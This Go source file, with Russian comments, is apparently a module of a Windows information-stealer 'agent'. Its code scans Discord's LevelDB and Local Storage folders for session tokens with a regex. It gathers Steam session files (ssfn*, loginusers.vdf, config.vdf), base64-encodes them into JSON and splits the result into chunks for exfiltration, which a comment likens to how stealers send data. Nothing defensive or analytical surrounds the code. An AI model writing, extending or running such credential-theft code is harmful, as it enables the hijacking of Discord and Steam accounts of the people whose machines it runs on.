//go:build windows

package agent

// Steam и Discord: файлы сессий. Discord — только токены (regex по LevelDB),
// Steam — ssfn*/config.vdf/loginusers.vdf. Отправка JSON-файлом частями.

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"strings"
)

// Discord токен: mfa./две точки, длина как у JWT.
var discordRe = regexp.MustCompile(`[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,110}`)

func discordDirs() []string {
	app := os.Getenv("APPDATA")
	if app == "" {
		return nil
	}
	var out []string
	for _, d := range []string{"discord", "discordcanary", "discordptb", "Lightcord"} {
		out = append(out, filepath.Join(app, d))
	}
	return out
}

// discordTokens — токены из Local Storage / leveldb.
func discordTokens() []string {
	seen := map[string]bool{}
	var out []string
	for _, dir := range discordDirs() {
		_ = filepath.Walk(dir, func(p string, fi os.FileInfo, err error) error {
			if err != nil || fi == nil || fi.IsDir() {
				return nil
			}
			if !strings.Contains(p, "leveldb") && !strings.Contains(p, "Local Storage") {
				return nil
			}
			if fi.Size() > 4<<20 {
				return nil
			}
			raw, err := os.ReadFile(p)
			if err != nil {
				return nil
			}
			for _, m := range discordRe.FindAll(raw, 5) {
				t := string(m)
				if !seen[t] {
					seen[t] = true
					out = append(out, t)
				}
			}
			return nil
		})
	}
	return out
}

func steamRoots() []string {
	var out []string
	for _, base := range []string{os.Getenv("ProgramFiles(x86)"), os.Getenv("ProgramFiles")} {
		if base != "" {
			out = append(out, filepath.Join(base, "Steam"))
		}
	}
	app := os.Getenv("APPDATA")
	if app != "" {
		out = append(out, filepath.Join(app, "..", "Local", "Steam"))
	}
	return out
}

type pair struct {
	Name string `json:"name"`
	Data string `json:"data"` // base64
}

// stealSteamDiscord — JSON: tokens (discord) + файлы (steam), части как у стилеров.
func stealSteamDiscord() ([]string, error) {
	payload := map[string]any{"discord": discordTokens()}
	var files []pair
	for _, root := range steamRoots() {
		if _, err := os.Stat(root); err != nil {
			continue
		}
		_ = filepath.Walk(root, func(p string, fi os.FileInfo, err error) error {
			if err != nil || fi == nil || fi.IsDir() || fi.Size() > 4<<20 {
				return nil
			}
			b := strings.ToLower(filepath.Base(p))
			if strings.HasPrefix(b, "ssfn") || b == "loginusers.vdf" || (b == "config.vdf" && strings.Contains(p, "config")) {
				if raw, err := os.ReadFile(p); err == nil {
					rel, _ := filepath.Rel(root, p)
					files = append(files, pair{Name: rel, Data: base64.StdEncoding.EncodeToString(raw)})
				}
			}
			return nil
		})
	}
	payload["steam_files"] = files
	body, err := json.Marshal(payload)
	if err != nil {
		return nil, err
	}
	if len(payload["discord"].([]string)) == 0 && len(files) == 0 {
		return nil, fmt.Errorf("ни Discord, ни Steam не найдены")
	}
	const part = 4 << 20
	meta, _ := json.Marshal(map[string]any{"name": "steam_discord.json",
		"discord": len(payload["discord"].([]string)), "steam": len(files), "size": len(body)})
	parts := []string{string(meta)}
	for i := 0; i < len(body); i += part {
		end := i + part
		if end > len(body) {
			end = len(body)
		}
		parts = append(parts, base64.StdEncoding.EncodeToString(body[i:end]))
	}
	return parts, nil
}
